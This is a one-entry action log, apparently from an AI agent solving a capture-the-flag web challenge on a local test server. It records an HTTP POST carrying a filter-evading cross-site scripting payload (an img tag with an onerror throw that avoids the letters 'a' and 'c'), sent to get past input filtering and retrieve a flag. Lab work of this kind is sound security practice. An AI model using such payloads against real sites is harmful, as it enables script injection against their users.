# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证不含a/c字符的img+throw payload是否绕过过滤并触发XSS或返回flag","directly_call_identifier":"xss_no_ac_img_throw_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"flag","method":"POST","post-params":"name=\u003cimg/src=x onerror=throw('XSS')\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"identifier":"xss_no_ac_img_throw_bypass","next_movements":[{"id":"xss_no_a_payload_bypass","op":"doing"}]}
```

